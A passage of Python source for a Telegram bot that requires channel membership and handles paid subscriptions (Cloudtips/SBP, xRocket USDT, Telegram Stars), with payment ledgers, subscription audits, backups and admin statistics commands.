    invite = await resolve_invite_channel()
    main_invite = await resolve_main_invite()
    missing = []
    for e in _channel_entries(base, invite, main_invite):
        try:
            m = await bot.get_chat_member(e["id"], uid)
            ok = m.status in ("member", "administrator", "creator")
        except Exception as ex:
            txt = str(ex).lower()
            # Telegram refused the *check* itself (the bot is a plain
            # member of the channel or lost its admin rights — without
            # admin a bot cannot read the member list at all). Locking
            # every user out over that would brick the bot, so fail open
            # and shout in the log. "user not found" stays a real miss.
            refusal = ("not enough rights" in txt
                       or "chat not found" in txt
                       or "member list is inaccessible" in txt
                       or "chat_admin_required" in txt
                       or "admin required" in txt
                       or "bot is not a member" in txt
                       or "not a member of the" in txt)
            if refusal:
                log.warning("channel check refused in %s: %s",
                            e["title"], ex)
                ok = True
            else:
                ok = False
        if not ok:
            missing.append(e)
    _CHANNEL_MEM[uid] = (now, missing)
    return missing


def channel_kb(missing: list[dict]) -> InlineKeyboardMarkup:
    rows = [[_btn(text=f"📣 Вступить: {e['title']}",
                                  url=e["link"])] for e in missing]
    rows.append([_btn(
        text="✅ Я подписался",
        callback_data="gate:check")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def channel_text(missing: list[dict]) -> str:
    names = "\n".join(f"• <b>{html_mod.escape(str(e['title']))}</b>"
                       for e in missing)
    return (bq(f"<b>{NAME}</b>  ·  доступ")
            + "\n\n🔒 <b>Только для подписчиков канала</b>:"
            + f"\n{names}"
            + "\n\nвступи во все — и жми «я подписался»")


@router.my_chat_member()
async def on_bot_chat_member(cm):
    """Auto-save the channel id once the bot is added there."""
    chat = cm.chat
    if getattr(cm, "new_status", "") not in ("member", "administrator", "creator"):
        return
    if getattr(chat, "type", "") != "channel":
        return
    uname = (getattr(chat, "username", "") or "").lower()
    if uname == SUB_CHANNEL_USERNAME.lower() or get_channel_id() == chat.id:
        if get_channel_id() != chat.id:
            set_channel_id(chat.id)
            log.info("sub channel saved: %s (%s)", chat.id, chat.title)
        return
    # any other channel the bot was added to is the main one. A private
    # invite gives no id, so membership could not be checked without this.
    subs = load_subs()
    if int(subs.get("__channel3_id") or 0):
        return                      # already known, keep the first one
    subs["__channel3_id"] = chat.id
    subs["__channel3_title"] = chat.title or ""
    save_subs(subs)
    _MAIN_INVITE_CACHE.update(id=chat.id, title=chat.title or "",
                              ts=time.time())
    log.info("main channel saved: %s (%s)", chat.id, chat.title)


async def channel_gate(cb: CallbackQuery, state: FSMContext) -> bool:
    """Require membership in every mandatory channel before any flow."""
    if user_is_admin(cb.from_user.id):
        return True
    missing = await channels_missing(cb.bot, cb.from_user.id)
    if not missing:
        return True
    await ui_edit(cb.message, _cx(channel_text(missing)), channel_kb(missing))
    await state.clear()
    return False


@router.callback_query(F.data == "gate:check")
async def gate_check(cb: CallbackQuery, state: FSMContext):
    _CHANNEL_MEM.pop(cb.from_user.id, None)   # fresh answer, not the 90 s cache
    ok = (user_is_admin(cb.from_user.id)
          or not await channels_missing(cb.bot, cb.from_user.id))
    if not ok:
        await cb.answer("❌ Подписка не найдена — вступи и нажми ещё раз",
                        show_alert=True)
        return
    await cb.answer("✅ Подписка подтверждена")
    await state.clear()
    await ui_edit(cb.message, _cx(hero_caption(cb.from_user.id)),
                  kb_main(cb.from_user.id))


async def count_valid_refs_async(user_id: int) -> int:
    """Real channel memberships + manual /refgive credit (never muted)."""
    users = load_users()
    rec = users.get(str(user_id), {})
    refs = rec.get("refs", [])
    credit = rec.get("ref_credit", 0) or 0
    if not refs:
        return credit
    cid = get_channel_id()
    if not cid:
        return credit
    good = 0
    for rid in refs:
        try:
            m = await botRefCtx["bot"].get_chat_member(cid, rid)
            if m.status in ("member", "administrator", "creator"):
                good += 1
        except Exception:
            continue
    return good + credit


PAY_STATS_FILE = Path(__file__).parent / "pay_stats.json"
CUR_BY_METHOD = {"cloudtips": "\u20bd", "xrocket": "USDT", "stars": "\u2b50"}


def load_pay_stats() -> list:
    try:
        return json.loads(PAY_STATS_FILE.read_text(encoding="utf-8"))
    except Exception:
        return []


PAY_LEDGER_FILE = Path(__file__).parent / "payments.jsonl"


def save_pay_stats(recs: list) -> None:
    _atomic_write_text(
        PAY_STATS_FILE, json.dumps(recs[-2000:], ensure_ascii=False))


def _append_pay_ledger(rec: dict) -> None:
    """Append-only mirror of pay_stats.json.

    pay_stats.json is read-modify-write: two runners (prod, test, cashier) that
    load it at the same time each write back their own list and one payment
    disappears. The ledger is only ever appended, so a lost frame is recoverable
    from the next line instead of vanishing.
    """
    try:
        with open(PAY_LEDGER_FILE, "a", encoding="utf-8", newline="") as fh:
            fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
    except Exception as e:
        print(f"pay ledger append failed: {e}")


def bump_pay_stats(uid: int, plan: str, method: str,
                   amount: float, cur: str) -> None:
    recs = load_pay_stats()
    rec = {"ts": round(time.time(), 3), "uid": uid, "plan": plan,
           "method": method, "amount": round(amount, 2), "cur": cur}
    recs.append(rec)
    save_pay_stats(recs)
    _append_pay_ledger(rec)
    # cooldown=600 used to drop every payment after the first in a 10-minute
    # window: the record sat in a working copy that died with the runner.
    commit_file_to_repo("pay_stats.json", "pay stats update", cooldown=0)
    commit_file_to_repo("payments.jsonl", f"pay ledger: {method}", cooldown=0)


def sub_quality(subs: dict, user_id: int) -> tuple[str, str]:
    """(state, until_str). state: admin|forever|active|free|expired"""
    if user_is_admin(user_id):
        return "admin", "\u0431\u0435\u0437 \u043b\u0438\u043c\u0438\u0442\u043e\u0432"
    rec = subs.get(str(user_id), {})
    if rec.get("premium") and (rec.get("forever")
                               or float(rec.get("until") or 0) > time.time()):
        until = rec.get("until") or 0
        label = ("\u043d\u0430\u0432\u0441\u0435\u0433\u0434\u0430"
                 if rec.get("forever") else
                 datetime.fromtimestamp(until).strftime("%d.%m.%Y %H:%M"))
        return "premium", label
    if rec.get("forever"):
        return "forever", "\u043d\u0430\u0432\u0441\u0435\u0433\u0434\u0430"
    until = rec.get("until", 0)
    if until and until > time.time():
        d = datetime.fromtimestamp(until).strftime("%d.%m.%Y %H:%M")
        return "active", d
    if until:
        return "expired", "\u0438\u0441\u0442\u0435\u043a\u043b\u0430"
    return "free", "\u2014"


async def sub_gate(cb: CallbackQuery, state: FSMContext) -> bool:
    """Call inside menu handlers; returns True to continue flow."""
    subs = load_subs()
    s, until = sub_quality(subs, cb.from_user.id)
    if s in ("admin", "forever", "active", "premium"):
        return True
    caption = (
        bq(f"<b>{NAME}</b>  —  Оплата")
        + "\n\nДля запуска нужна подписка. Выбери способ оплаты:"
    )
    rows = [
        [_btn(text="💳 Карта РФ / СБП (₽)", callback_data="sub:pm:ct")],
        [_btn(text="⭐️ Telegram Stars", callback_data="sub:pm:xtr")],
        [_btn(text="⚡ xRocket (USDT)", callback_data="sub:pm:xr")],
        [_btn(text="⬅️ Назад", callback_data="back:home")],
    ]
    await state.clear()
    try:
        await ui_edit(cb.message, _cx(caption), InlineKeyboardMarkup(inline_keyboard=rows))
    except Exception:
        pass
    await cb.answer()
    return False


def activate_plan(subs: dict, user_id: int, plan_key: str) -> dict:
    pl = SUB_PLANS.get(plan_key)
    if pl is None:
        log.warning("activate_plan: unknown plan %s — ignored", plan_key)
        return subs.setdefault(str(user_id), {})
    if plan_key == "prem" and user_id in _PREM_REQUIRES_BASE:
        if not _has_base_sub(subs, user_id):
            raise ValueError("premium_requires_base")
    rec = subs.setdefault(str(user_id), {})
    if plan_key == "prem":
        rec["premium"] = True
    if pl["days"] is None:
        rec["forever"] = True
    else:
        now = time.time()
        base = float(rec.get("until") or 0)
        if base <= now and not rec.get("forever"):
            # a fresh purchase after expiry must not resurrect an old premium
            rec.pop("premium", None)
        rec["until"] = max(base, now) + pl["days"] * 86400
    save_subs(subs)
    persist_now("subs", f"subs paid: plan {plan_key} for {user_id}")
    return rec


# ── subscriptions audit ─────────────────────────────────
def _fmt_until(ts: float) -> str:
    return datetime.fromtimestamp(ts).strftime("%d.%m.%Y %H:%M") if ts else "—"


def try_activate_plan(subs: dict, user_id: int, pk: str) -> tuple[bool, str]:
    """activate_plan that never raises premium_requires_base.

    Payment paths must not crash (and never silently skip): callers get
    (ok, err) and can tell the user instead of losing a paid order."""
    try:
        activate_plan(subs, user_id, pk)
        return True, ""
    except ValueError as ve:
        if "premium_requires_base" in str(ve):
            return False, "premium_requires_base"
        raise


def sub_expected_until(plan: str, ts: float) -> float:
    """Expiry a paid order of `plan` bought at `ts` must produce."""
    pl = SUB_PLANS.get(plan_key(plan))
    if not pl or pl["days"] is None:
        return 0.0
    return float(ts) + float(pl["days"]) * 86400


def subs_revoke_expired() -> list[str]:
    """Drop the premium flag from terms that already ended.

    has_premium checks `until`, but the flag survives expiry and the next
    base purchase would extend `until` and silently resurrect premium. Runs
    on boot after the store audit (which can restore the flag from the doc),
    then saves back so the doc is clean too."""
    subs = load_subs()
    now = time.time()
    revoked = []
    for uid, rec in subs.items():
        if str(uid).startswith("__") or not isinstance(rec, dict):
            continue
        if rec.get("forever"):
            continue
        until = float(rec.get("until") or 0)
        if until and until <= now and rec.get("premium"):
            rec.pop("premium", None)
            revoked.append(str(uid))
    if revoked:
        save_subs(subs)
        persist_now("subs", f"revoke expired premium: {len(revoked)}")
        log.info("subs: premium revoked for %d expired terms", len(revoked))
    return revoked


async def subs_audit(repair: bool = True) -> list[str]:
    """Reconcile subs.json with the Telegram store doc and the paid ledger.

    Three recovery layers, each one keeps the larger value — an entry is
    never shortened, so an expired-but-replayed order cannot revive a term:
      1. store doc records missing from the repo copy;
      2. store doc term longer than the local one;
      3. paid star orders whose days never landed (grant loop died between
         activate_plan() and the store push).
    Returns human-readable fix lines; writes nothing when repair is False.
    """
    subs = load_subs()
    fixes: list[str] = []

    fid = (store._INDEX.get("subs") or {}).get("file_id")
    doc: dict = {}
    if fid:
        try:
            txt = await store._tg_read("subs", fid)
            if txt:
                doc = json.loads(txt) or {}
        except Exception as e:
            log.warning("subs_audit: store read %s", e)
    for uid_s, rec in doc.items():
        if not isinstance(rec, dict):
            continue
        cur = subs.get(uid_s)
        if cur is None:
            subs[uid_s] = dict(rec)
            fixes.append(
                f"сторе → файл: <code>{uid_s}</code> · "
                + ("навсегда" if rec.get("forever")
                   else _fmt_until(float(rec.get("until") or 0))))
            continue
        until_doc = float(rec.get("until") or 0)
        until_cur = float(cur.get("until") or 0)
        if until_doc > until_cur + 60:
            cur["until"] = until_doc
            fixes.append(f"срок из стора: <code>{uid_s}</code> → {_fmt_until(until_doc)}")
        if rec.get("forever") and not cur.get("forever"):
            cur["forever"] = True
            fixes.append(f"«навсегда» из стора: <code>{uid_s}</code>")
        if rec.get("premium") and not cur.get("premium"):
            cur["premium"] = True
            fixes.append(f"premium из стора: <code>{uid_s}</code>")

    try:
        orders = await star_orders_read()
    except Exception as e:
        log.warning("subs_audit: orders %s", e)
        orders = []
    now = time.time()
    for o in orders:
        if not isinstance(o, dict):
            continue
        try:
            uid = str(int(o.get("uid") or 0))
            pk = plan_key(str(o.get("plan") or ""))
            ts = float(o.get("ts") or 0)
        except Exception:
            continue
        if uid == "0" or not ts:
            continue
        rec = subs.setdefault(uid, {})
        stars = int(o.get("amount") or 0)
        if pk == "prem":
            # Kanha's _PREM_REQUIRES_BASE backstop: premium needs a base sub
            try:
                _uid_int = int(uid)
            except Exception:
                _uid_int = 0
            if (_uid_int in _PREM_REQUIRES_BASE
                    and not _has_base_sub(subs, _uid_int)):
                continue
            if not rec.get("premium") or not rec.get("forever"):
                rec["premium"] = True
                rec["forever"] = True
                fixes.append(f"премиум по оплате ({stars}⭐): <code>{uid}</code>")
            continue
        exp = sub_expected_until(pk, ts)
        cur_until = float(rec.get("until") or 0)
        # replay only raises a live term; never resurrect a revoked one
        if exp > cur_until + 1 and exp > now:
            rec["until"] = exp
            tail = "" if exp > now else " (уже истёк)"
            fixes.append(f"оплата {pk} ({stars}⭐): <code>{uid}</code> → "
                         f"{_fmt_until(exp)}{tail}")

    if fixes and repair:
        save_subs(subs)
        persist_now("subs", f"subs audit: {len(fixes)} fixes")
        log.info("subs_audit: %d fixes applied", len(fixes))
    return fixes


DB_BACKUP_DIR = Path(__file__).parent / "db"
DB_SNAPSHOT_STAMP = DB_BACKUP_DIR / "last_snapshot.txt"


async def db_snapshot(force: bool = False) -> list[str]:
    """Rolling git copy of users/subs — a second copy next to the Telegram doc.

    One snapshot per day (UTC). A dead store doc or a bad runner checkout
    still leaves a restorable JSON in git history.
    """
    day = time.strftime("%Y-%m-%d")
    if not force and DB_SNAPSHOT_STAMP.exists():
        try:
            if DB_SNAPSHOT_STAMP.read_text(encoding="utf-8").strip() == day:
                return []
        except Exception:
            pass
    DB_BACKUP_DIR.mkdir(exist_ok=True)
    made: list[str] = []
    for kind, src in (("users", USERS_FILE), ("subs", SUBS_FILE)):
        try:
            text = src.read_text(encoding="utf-8")
            n = len(json.loads(text))        # never snapshot a broken file
            if not n:
                continue
            dst = DB_BACKUP_DIR / f"{kind}.backup.json"
            if dst.exists():
                try:
                    if json.loads(dst.read_text(encoding="utf-8")) == json.loads(text):
                        continue
                except Exception:
                    pass
            _atomic_write_text(dst, text)
            commit_file_to_repo(f"db/{kind}.backup.json",
                                f"db snapshot {kind} {day}", cooldown=0)
            made.append(f"{kind}: {n} записей")
        except Exception as e:
            log.warning("db_snapshot %s: %s", kind, e)
    try:
        _atomic_write_text(DB_SNAPSHOT_STAMP, day)
    except Exception:
        pass
    return made


async def db_reconcile_loop() -> None:
    """Every 30 min: union the store docs back into the files, then heal."""
    await asyncio.sleep(90)
    while True:
        try:
            await store.bootstrap({"users": USERS_FILE, "subs": SUBS_FILE})
            await subs_audit(repair=True)
            await db_snapshot()
        except Exception as e:
            log.warning("db reconcile: %s", e)
        await asyncio.sleep(1800)


@router.message(Command("subsaudit"))
async def cmd_subs_audit(msg: Message):
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    note = await msg.answer(_cx("🩺 сверяю файл · стор · оплаты…"),
                            parse_mode=ParseMode.HTML)
    try:
        fixes = await subs_audit(repair=True)
    except Exception as e:
        await note.edit_text(_cx(f"🔴 аудит упал: <code>{html_mod.escape(str(e))}</code>"),
                             parse_mode=ParseMode.HTML)
        return
    subs = load_subs()
    now = time.time()
    act = sum(1 for r in subs.values() if isinstance(r, dict)
              and (r.get("forever") or float(r.get("until") or 0) > now))
    head = (bq(f"<b>{NAME}</b>  ·  🩺 Аудит подписок")
            + f"\n\n📦 записей: <b>{len(subs)}</b> · активных: <b>{act}</b>")
    body = ("\n\n" + "\n".join("• " + x for x in fixes[:40])
            if fixes else "\n\nвсё сходится, потерь нет")
    foot = (f"\n\n🟢 Успешно: {len(fixes)}"
            f"\n🔴 Ошибки: 0")
    try:
        await note.edit_text(_cx(head + body + foot), parse_mode=ParseMode.HTML)
    except Exception:
        await msg.answer(_cx(head + body + foot), parse_mode=ParseMode.HTML)


# ── subscriptions UI ────────────────────────────────────
@router.callback_query(F.data == "sub:shop")
async def sub_shop(cb: CallbackQuery, state: FSMContext):
    subs = load_subs()
    s, until = sub_quality(subs, cb.from_user.id)
    caption = (
        bq(f"<b>{NAME}</b>  —  Оплата")
        + "\n\nВыбери способ оплаты:"
    )
    rows = [
        [_btn(text="💳 Карта РФ / СБП (₽)", callback_data="sub:pm:ct")],
        [_btn(text="⭐️ Telegram Stars", callback_data="sub:pm:xtr")],
        [_btn(text="⚡ xRocket (USDT)", callback_data="sub:pm:xr")],
        [_btn(text="⬅️ Назад", callback_data="back:home")],
    ]
    await ui_edit(cb.message, _cx(caption), InlineKeyboardMarkup(inline_keyboard=rows))
    await cb.answer()


def _pilot_only(cb: CallbackQuery) -> bool:
    """PAY_METHODS_ADMIN=None → методы открыты всем; иначе пилот одного id."""
    return (PAY_METHODS_ADMIN is not None
            and cb.from_user.id != PAY_METHODS_ADMIN)


@router.callback_query(F.data.startswith("sub:pm:"))
async def sub_paymethod(cb: CallbackQuery, state: FSMContext):
    if _pilot_only(cb):
        await cb.answer("⚠️ Метод ещё на тесте", show_alert=True)
        return
    m = cb.data.rsplit(":", 1)[1]
    _subs   = load_subs()
    _plans  = _visible_plans(cb.from_user.id, _subs)
    _prem_hidden = cb.from_user.id in _PREM_REQUIRES_BASE and \
                   not _has_base_sub(_subs, cb.from_user.id)
    _prem_note = ("\n\n⚠️ <i>Премиум доступен только при активной базовой подписке.</i>"
                  if _prem_hidden else "")
    if m == "xtr":
        caption = (
            bq(f"<b>{NAME}</b>  —  ⭐ Telegram Stars")
            + "\n\nОплата звёздами Telegram.\nВыбери срок:"
        )
        rows = []
        for pk, pl in _plans:
            glyph = PLAN_EMOJI.get(pk, "📦")
            link = await arch_star_link(pk, cb.from_user.id)
            rows.append([_btn(
                text=f"{glyph} {pl['label']} — {STARS_PRICES[pk]} ⭐",
                url=link or f"https://t.me/{ARCH_BOT_USERNAME}?start=buy_xtr_{pk}")])
    elif m == "ct":
        caption = (
            bq(f"<b>{NAME}</b>  —  💳 Карта РФ / СБП")
            + "\n\nКарта любого банка РФ или СБП через Cloudtips.\nВыбери срок:"
        )
        rows = [[_btn(
                    text=f"{PLAN_EMOJI.get(pk, '📦')} {pl['label']} — "
                         f"{ct_price_rub(pk):.0f} ₽",
                    callback_data=f"sub:buy:ct:{pk}")]
                for pk, pl in _plans]
    else:
        caption = (
            bq(f"<b>{NAME}</b>  —  🚀 xRocket")
            + "\n\nИнвойс в USDT через @xrocket.\nВыбери срок:"
        )
        rows = [[_btn(
                    text=f"{PLAN_EMOJI.get(pk, '📦')} {pl['label']} — "
                         f"{pl['price']:g} USDT",
                    callback_data=f"sub:buy:xrocket:{pk}")]
                for pk, pl in _plans]
    caption += _prem_note
    rows.append([_btn(
        text="✏️ Свои дни (1–90)", callback_data=f"sub:cdays:{m}")])
    rows.append([_btn(text="⬅️ К способам", callback_data="sub:shop")])
    await ui_edit(cb.message, _cx(caption), InlineKeyboardMarkup(inline_keyboard=rows))
    await cb.answer()


@router.callback_query(F.data.startswith("sub:cdays:"))
async def sub_custom_start(cb: CallbackQuery, state: FSMContext):
    m = cb.data.rsplit(":", 1)[1]
    if m not in ("xtr", "ct", "xr"):
        await cb.answer("❌", show_alert=True)
        return
    await state.update_data(custom_pay=m)
    await state.set_state(SubCustom.days)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b>  —  ✏️ Свои дни")
                    + "\n\nПришли число дней подписки: <b>1–90</b>."
                    + "\nЦена посчитается по тарифу и округлится вверх."), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад",
                                  callback_data=f"sub:pm:{m}")]]))
    await cb.answer()


@router.message(SubCustom.days)
async def sub_custom_days(msg: Message, state: FSMContext):
    txt = (msg.text or "").strip()
    if not txt.isdigit() or not (1 <= int(txt) <= 90):
        await msg.answer(_cx("❌ Нужно целое число дней от <b>1</b> до <b>90</b>."),
                         parse_mode=ParseMode.HTML)
        return
    n = int(txt)
    m = (await state.get_data()).get("custom_pay") or "xr"
    pk = register_custom_plan(n)
    pl = SUB_PLANS[pk]
    try:
        await _persist_paths([CUSTOM_PLANS_FILE.name],
                             f"custom plan {pk}: {pl['price']:g} USDT")
    except Exception as e:
        log.warning("custom plan persist failed: %s", e)
    await state.clear()
    if m == "xtr":
        price_line = f"{STARS_PRICES[pk]} ⭐"
        link = await arch_star_link(pk, msg.from_user.id)
        if not link:
            await msg.answer(_cx("⚠️ Звёзды сейчас недоступны — выбери другой "
                                 "способ оплаты."), parse_mode=ParseMode.HTML)
            return
        rows = [[_btn(
            text=f"⭐ Оплатить {STARS_PRICES[pk]} ⭐", url=link)]]
    elif m == "ct":
        price_line = f"{ct_price_rub(pk):.0f} ₽"
        rows = [[_btn(
            text=f"💳 Оплатить {ct_price_rub(pk):.0f} ₽",
            callback_data=f"sub:buy:ct:{pk}")]]
    else:
        price_line = f"{pl['price']:g} USDT"
        rows = [[_btn(
            text=f"🚀 Оплатить {pl['price']:g} USDT",
            callback_data=f"sub:buy:xrocket:{pk}")]]
    rows.append([_btn(
        text="⬅️ Назад", callback_data=f"sub:pm:{m}")])
    await msg.answer(_cx(
        bq(f"<b>{NAME}</b>  —  🗓 {n} дн.")
        + f"\n\n💳 <b>{pl['label']}</b> — <b>{price_line}</b>"
        + "\nПодписка включится автоматически после оплаты."),
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows))


@router.callback_query(F.data.startswith("sub:buy:"))
async def sub_buy(cb: CallbackQuery, state: FSMContext):
    parts = cb.data.split(":")          # sub:buy:<method>:<plan> | sub:buy:<plan>
    pk = parts[-1]
    method = parts[2] if len(parts) == 4 else "xrocket"
    pl = SUB_PLANS.get(pk)
    if not pl:
        await cb.answer("❌", show_alert=True)
        return

    if method == "xtr":
        # stars now collect on the cashier bot — point the user there
        await cb.answer(f"⭐ Оплата звёздами идёт в @{ARCH_BOT_USERNAME}",
                        show_alert=True)
        return

    if method == "ct":
        if _pilot_only(cb):
            await cb.answer("⚠️ Метод ещё на тесте", show_alert=True)
            return
        uid = cb.from_user.id
        # anti-abuse: one open invoice per user + purchase cooldown
        _pend_chk = load_ct_pending()
        if str(uid) in _pend_chk:
            await cb.answer("У тебя уже висит неоплаченный счёт — "
                            "оплати или жми «Я оплатил».", show_alert=True)
            return
        _ago = time.time() - _ct_buy_times.get(uid, 0)
        if _ago < 60:
            await cb.answer(f"Слишком часто — подожди {int(60 - _ago)} сек.",
                            show_alert=True)
            return
        _ct_buy_times[uid] = time.time()
        amount = ct_amount(uid, pk)
        pay_url = f"{CLOUDTIPS_PAGE}?amount={amount}"
        try:
            sbp_txn, sbp_id, sbp_url = await ct_sbp_create(float(amount))
        except Exception as e:
            log.error("ct sbp on buy: %s", e)
            sbp_txn, sbp_id, sbp_url = None, None, None
        pend = load_ct_pending()
        pend[str(uid)] = {"plan": pk, "amount": amount, "ts": time.time()}
        if sbp_txn:
            pend[str(uid)]["sbp_txn"] = sbp_txn
            pend[str(uid)]["sbp_id"] = sbp_id
            pend[str(uid)]["sbp_url"] = sbp_url
        save_ct_pending(pend)
        try:
            _b = await ct_fetch_balance()
            if _b is not None:
                pend[str(uid)]["base"] = _b
                save_ct_pending(pend)
        except Exception:
            pass
        price_r = f"{ct_price_rub(pk):.0f}"
        caption = (
            bq(f"<b>{NAME}</b>  —  💳 Оплата Cloudtips")
            + f"\n\n💳 <b>{pl['label']}</b> — <b>{price_r} ₽</b>"
            + f"\n🧾 Сумма к оплате: <b>{amount} ₽</b>\n\n"
            + "Подписка включится <b>автоматически</b>."
        )
        if sbp_url:
            pay_btn = [_btn(
                text=f"💰 Оплатить через СБП {amount} ₽",
                url=sbp_url)]
        else:
            pay_btn = [_btn(
                text=f"💰 Оплатить {amount} ₽",
                url=pay_url)]
        rows = [pay_btn,
                [_btn(
                    text="✅ Я оплатил",
                    callback_data=f"sub:ctpaid:{pk}")],
                [_btn(
                    text="⬅️ Назад",
                    callback_data="sub:pm:ct")]]
        await ui_edit(cb.message, _cx(caption), InlineKeyboardMarkup(inline_keyboard=rows))
        await cb.answer()
        return

    # ── xrocket (USDT, everyone) ──
    if not XROCKET_TOKEN:
        await cb.answer("Оплата не настроена (XROCKET_TOKEN)", show_alert=True)
        return
    payload = {"kind": "sub", "plan": pk, "tgId": str(cb.from_user.id)}
    try:
        j = await xrocket_create_invoice(pl["price"], payload,
                                         f"{NAME} subscription {pl['label']}")
    except Exception as e:
        log.error("xrocket invoice failed: %s", e)
        await cb.answer("❌ Сервис оплаты недоступен", show_alert=True)
        return
    inv_id = j.get("id")
    pay_url = (j.get("links") or {}).get("telegramBotLink")
    if not inv_id or not pay_url:
        log.error("xrocket bad invoice: %s", j)
        await cb.answer("❌ Инвойс не создан", show_alert=True)
        return
    data = await state.get_data()
    pend = data.get("pend", {})
    pend[str(inv_id)] = {"user": cb.from_user.id, "plan": pk, "ts": time.time(),
                         "method": "xrocket"}
    await state.update_data(pend=pend)
    price_s = f"{pl['price']:g}"
    caption = (
        bq(f"<b>{NAME}</b>  —  Оплата")
        + f"\n\n💳 <b>{pl['label']}</b> — <b>{price_s} USDT</b>"
        + f"\n🧾 <b>Invoice:</b> <code>{inv_id}</code>\n\n"
        + "Оплати в @xrocket по кнопке,\nзатем вернись и нажми <b>🔍 Проверить</b>."
    )
    await ui_edit(cb.message, _cx(caption), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="💰 Оплатить", url=pay_url)],
            [_btn(text="🔎 Проверить", callback_data=f"sub:check:{inv_id}")],
            [_btn(text="⬅️ Назад", callback_data="sub:pm:xr")],
        ]))
    await cb.answer()


@router.callback_query(F.data.startswith("sub:ctpaid:"))
async def sub_ct_paid(cb: CallbackQuery, state: FSMContext):
    """Buyer pressed 'I paid' → poll now; auto-confirm or wait."""
    pk = cb.data.rsplit(":", 1)[1]
    if pk not in SUB_PLANS:
        await cb.answer("❌", show_alert=True)
        return
    uid = cb.from_user.id
    try:
        await ct_poll_once(cb.bot)
    except Exception as e:
        log.error("ct paid poll: %s", e)
    pend = load_ct_pending()
    rec = pend.get(str(uid))
    _stale = (rec and rec.get("sbp_txn")
              and time.time() - rec.get("ts", 0) > 600)
    if rec and (not rec.get("sbp_txn") or _stale):
        try:
            _txn, _sid, _url = await ct_sbp_create(
                float(rec.get("amount", 0)))
        except Exception as e:
            log.error("ct sbp regen: %s", e)
            _txn, _sid, _url = None, None, None
        if _txn:
            rec["sbp_txn"] = _txn
            rec["sbp_id"] = _sid
            rec["sbp_url"] = _url
            rec["ts"] = time.time()
            rec.pop("alerted", None)
            save_ct_pending(pend)
            try:
                rows = [[_btn(
                            text=b.text,
                            url=b.url,
                            callback_data=b.callback_data)
                        for b in _r]
                        for _r in
                        cb.message.reply_markup.inline_keyboard]
                _upd = False
                for _r in rows:
                    for _b in _r:
                        if (_b.url or "").startswith("https://qr.nspk.ru"):
                            _b.url = _url
                            _upd = True
                if not _upd:
                    _idx = 0
                    for _i, _r in enumerate(rows):
                        if any((b.callback_data or "").startswith(
                                "sub:ctpaid") for b in _r):
                            _idx = _i
                            break
                    rows.insert(_idx, [_btn(
                        text=f"💰 Оплатить через СБП {rec.get('amount')} ₽",
                        url=_url)])
                await cb.message.edit_reply_markup(
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows))
            except Exception as e:
                log.error("ct sbp rekb: %s", e)
            await cb.answer("Свежая СБП-ссылка — жми кнопку оплаты.",
                            show_alert=True)
            return
    if str(uid) not in pend:
        subs = load_subs()
        s, until = sub_quality(subs, uid)
        try:
            await cb.message.edit_caption(
                caption=_cx(bq(f"<b>{NAME}</b> — оплата подтверждена ✅")
                            + f"\n\n✅ Подписка: <b>{s}</b> ({until})"
                            + "\nМожно пользоваться!"),
                parse_mode=ParseMode.HTML)
        except Exception:
            pass
        await cb.answer("Оплата найдена — подписка активна ✅")
        return
    await cb.answer("Платёж пока не дошёл — включу автоматически, "
                    "как только придёт (проверка каждые 45 сек).",
                    show_alert=True)


def telemetry_text() -> str:
    """Shared metrics text for /stats and the Telemetry button."""
    recs = load_pay_stats()
    now = time.time()

    def _rev(window: float):
        rows = [r for r in recs if now - r.get("ts", 0) < window]
        out = {}
        for r in rows:
            m = r.get("method", "?")
            amt, cnt = out.get(m, (0.0, 0))
            out[m] = (amt + float(r.get("amount", 0)), cnt + 1)
        return out, len(rows)

    d24, n24 = _rev(86400)
    d7, n7 = _rev(7 * 86400)
    dall, nall = _rev(10 ** 9)

    def _fmt(d: dict) -> str:
        if not d:
            return "\u2014"
        return " | ".join(
            f"{k}: {v[0]:g} {CUR_BY_METHOD.get(k, '')} \u00d7{v[1]}"
            for k, v in sorted(d.items()))

    subs = load_subs()
    active = sum(1 for v in subs.values()
                 if v.get("forever") or v.get("until", 0) > now)
    users = load_users()
    payers = len({r.get("uid") for r in recs})
    conv = (payers / len(users) * 100) if users else 0
    return (bq(f"\U0001f4ca <b>{NAME}</b> \u2014 \u043c\u0435\u0442\u0440\u0438\u043a\u0438")
            + "\n\n<b>24\u0447</b>: " + _fmt(d24)
            + f" (\u043f\u043b\u0430\u0442\u0435\u0436\u0435\u0439 {n24})"
            + "\n<b>7\u0434</b>: " + _fmt(d7)
            + f" (\u043f\u043b\u0430\u0442\u0435\u0436\u0435\u0439 {n7})"
            + "\n<b>\u0432\u0441\u0451 \u0432\u0440\u0435\u043c\u044f</b>: " + _fmt(dall)
            + f" (\u043f\u043b\u0430\u0442\u0435\u0436\u0435\u0439 {nall})"
            + f"\n\n\U0001f464 \u042e\u0437\u0435\u0440\u043e\u0432: <b>{len(users)}</b>"
            + f" | \u041f\u043b\u0430\u0442\u0438\u043b\u0438: <b>{payers}</b> ({conv:.1f}%)"
            + f" | \u0410\u043a\u0442\u0438\u0432\u043d\u044b\u0445 \u043f\u043e\u0434\u043f\u0438\u0441\u043e\u043a: <b>{active}</b>")


@router.message(Command("stats"))
async def cmd_stats(msg: Message):
    """Admin: revenue by method, payers, conversion, active subs."""
    if not ADMIN_ID or msg.from_user.id != int(ADMIN_ID):
        return
    await msg.answer(_cx(telemetry_text()), parse_mode=ParseMode.HTML)


@router.callback_query(F.data == "menu:telemetry")
async def menu_telemetry(cb: CallbackQuery):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    await cb.answer()
    try:
        await ui_edit(cb.message, _cx(telemetry_text()), InlineKeyboardMarkup(inline_keyboard=[[
                _btn(
                    text="⬅️ \u041d\u0430\u0437\u0430\u0434",
                    callback_data="back:home")]]))
    except Exception as e:
        log.warning("telemetry render failed: %s", e)


@router.callback_query(F.data.startswith("sub:ctok:"))
async def sub_ct_ok(cb: CallbackQuery, state: FSMContext):
    """Admin approves cloudtips payment → activate plan."""
